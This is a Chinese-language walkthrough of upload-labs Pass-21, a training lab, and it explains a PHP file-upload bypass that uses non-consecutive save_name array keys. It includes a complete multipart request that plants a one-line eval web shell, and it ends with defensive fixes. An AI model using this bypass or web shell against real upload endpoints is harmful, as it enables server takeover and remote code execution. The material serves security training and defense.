# upload-labs Pass-21 数组绕过

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-21 |
| 校验 | MIME + 后缀白名单 + **数组处理** |
| 绕过 | **`save_name` 传数组 + 非连续下标** |

---

## 一、源码

```php
if(!empty($_FILES['upload_file'])){

    // ① MIME 检查
    $allow_type = array('image/jpeg','image/png','image/gif');
    if(!in_array($_FILES['upload_file']['type'],$allow_type)){
        $msg = "禁止上传该类型文件!";
    }else{

        // ② 取文件名
        $file = empty($_POST['save_name'])
              ? $_FILES['upload_file']['name']
              : $_POST['save_name'];

        // ③ 如果不是数组，才按 "." 切开
        if (!is_array($file)) {
            $file = explode('.', strtolower($file));
        }

        // ④ 后缀检查
        $ext = end($file);
        $allow_suffix = array('jpg','png','gif');
        if (!in_array($ext, $allow_suffix)) {
            $msg = "禁止上传该后缀文件!";
        }else{

            // ⑤ 拼接最终文件名
            $file_name = reset($file) . '.' . $file[count($file) - 1];
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH . '/' .$file_name;

            move_uploaded_file($temp_file, $img_path);
        }
    }
}
```

---

## 二、三个关键点

### 2.1 `save_name` 可以是数组

```php
$file = empty($_POST['save_name']) ? $_FILES['upload_file']['name'] : $_POST['save_name'];
```

**如果 POST 里传 `save_name[0]=...&save_name[1]=...`，`$_POST['save_name']` 就是数组。**

**而 `is_array($file)` 为真时，`explode` 那一步会被跳过。**

**→ 你完全控制 `$file` 数组的内容和下标。**

### 2.2 后缀检查看的是 `end($file)`

```php
$ext = end($file);          // 最后一个元素的值
if (!in_array($ext, ['jpg','png','gif'])) { 拒绝 }
```

**只要最后一个元素是 `jpg`/`png`/`gif` 就能过。**

### 2.3 文件名拼接用的是 `count($file)-1` 当**下标**

```php
$file_name = reset($file) . '.' . $file[count($file) - 1];
```

**注意：`count($file) - 1` 是一个**数字**，被当成数组的**键**去取值。**

**如果数组的键不是连续的 0,1,2…，这里就会取到一个"不存在"的元素。**

---

## 三、绕过：非连续下标

### 3.1 正常情况下

**传 `save_name[0]=shell.php&save_name[1]=jpg`：**

```
$file = [0 => 'shell.php', 1 => 'jpg']
count($file) = 2
reset($file) = 'shell.php'
$file[count-1] = $file[1] = 'jpg'

$file_name = 'shell.php' . '.' . 'jpg' = 'shell.php.jpg'
```

**结果 `shell.php.jpg`——默认配置下不执行。**

### 3.2 把下标跳开

**传 `save_name[0]=shell.php&save_name[2]=jpg`：**

```
$file = [0 => 'shell.php', 2 => 'jpg']
count($file) = 2
end($file)   = 'jpg'          ← 后缀检查通过 ✅
reset($file) = 'shell.php'
$file[count-1] = $file[1]     ← ★ 不存在！（只有 0 和 2）
```

**`$file[1]` 是 `null`，拼接结果是：**

```
$file_name = 'shell.php' . '.' . ''  =  'shell.php.'
```

**保存为 `shell.php.`**

**Windows 会去掉末尾的点 → 落地是 `shell.php`** ✅

---

## 四、完整请求

### 4.1 上传

```
POST /Pass-21/index.php HTTP/1.1
Content-Type: multipart/form-data; boundary=xxx

--xxx
Content-Disposition: form-data; name="upload_file"; filename="shell.jpg"
Content-Type: image/jpeg

<?php @eval($_POST['cmd']); ?>
--xxx
Content-Disposition: form-data; name="save_name[0]"

shell.php
--xxx
Content-Disposition: form-data; name="save_name[2]"

jpg
--xxx
Content-Disposition: form-data; name="submit"

submit
--xxx--
```

**三个要点：**

| 字段 | 值 | 为什么 |
| --- | --- | --- |
| `upload_file` 的 Content-Type | `image/jpeg` | 过 MIME 检查 |
| `save_name[0]` | `shell.php` | 决定文件名主体 |
| `save_name[2]` | `jpg` | 过后缀检查（`end()` 取它） |

**注意下标是 `0` 和 `2`——跳过了 `1`。**

### 4.2 结果

**文件落地为 `shell.php`（Windows 去掉了末尾的点）。**

**访问 `http://靶场/upload/shell.php`，PHP 执行。**

---

## 五、原理分析

### 5.1 这关防的是什么

**作者想防的是"多后缀"（`shell.php.jpg`）。**

**所以他只取"第一个元素"和"最后一个元素"来拼：**

```php
$file_name = reset($file) . '.' . $file[count($file)-1];
```

**思路是：不管你怎么切，最终只会是 `xxx.yyy` 两段。**

### 5.2 漏洞在哪

**`count($file) - 1` 假设了"数组的键是 0、1、2…连续递增"。**

**一旦键不连续，这个假设就崩了：**

```
[0 => 'shell.php', 2 => 'jpg']
     ↑ 键 0            ↑ 键 2
     但代码去取 $file[1] —— 不存在
```

**取到 `null` → 拼出 `shell.php.` → 末尾点被系统吃掉 → `.php`。**

### 5.3 这类问题的通用名字

**"数组下标假设"（Array Index Assumption）。**

**在 PHP 里很常见：**

```php
$arr = $_POST['list'];          // 用户可控的数组
$last = $arr[count($arr)-1];    // 假设键连续
```

**只要用户传 `list[0]=a&list[5]=b`，`$arr[1]` 就是 null。**

---

## 六、踩坑

### 坑 1：下标写成 0 和 1

**会得到 `shell.php.jpg`，不执行。**

**必须跳开：`0` 和 `2`。**

### 坑 2：MIME 没改

**`Content-Type` 必须是 `image/jpeg`/`png`/`gif` 之一。**

### 坑 3：以为是 Pass-20 的"末尾点"

**Pass-20 是"保存名带点"，Pass-21 是"拼接产生点"。**

**看起来结果一样，成因不同。**

### 坑 4：Linux 环境

**Linux 不会去掉末尾的点 → 落地就是 `shell.php.` → 不执行。**

**这关在 Windows 上才能用这个绕过。**

---

## 七、防御

### 7.1 不要用"数组下标"拼文件名

```php
// 错误
$file_name = reset($file) . '.' . $file[count($file) - 1];

// 正确：取最后一个"值"，不是按下标取
$parts = array_values($file);
$file_name = $parts[0] . '.' . end($parts);
```

**`array_values()` 会重排键，消除下标假设。**

### 7.2 更彻底：不要信用户的文件名

```php
$ext = strtolower(pathinfo($_FILES['upload_file']['name'], PATHINFO_EXTENSION));
if (!in_array($ext, ['jpg','png','gif'])) exit;

$newName = bin2hex(random_bytes(16)) . '.' . $ext;
move_uploaded_file($tmp, UPLOAD_PATH . '/' . $newName);
```

**完全不用 `save_name`，用户连文件名都碰不到。**

### 7.3 上传目录禁止执行

```nginx
location ^~ /upload/ {
    location ~ \.php$ { deny all; }
}
```

**兜底。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 校验 | MIME + 后缀白名单 |
| 绕过 | `save_name[0]=shell.php` + `save_name[2]=jpg` |
| 原理 | `count($file)-1` 取到了不存在的下标 |
| 结果 | 拼出 `shell.php.` → Windows 去点 → `shell.php` |
| 前提 | **Windows** |

**一句话**：

> **代码假设"数组键是连续的"，用户只要跳一个号，它就会拼出一个意外的文件名。**

---

## 参考

- [upload-labs GitHub](https://github.com/c0ny1/upload-labs)
- [PHP: array_values](https://www.php.net/manual/zh/function.array-values.php)
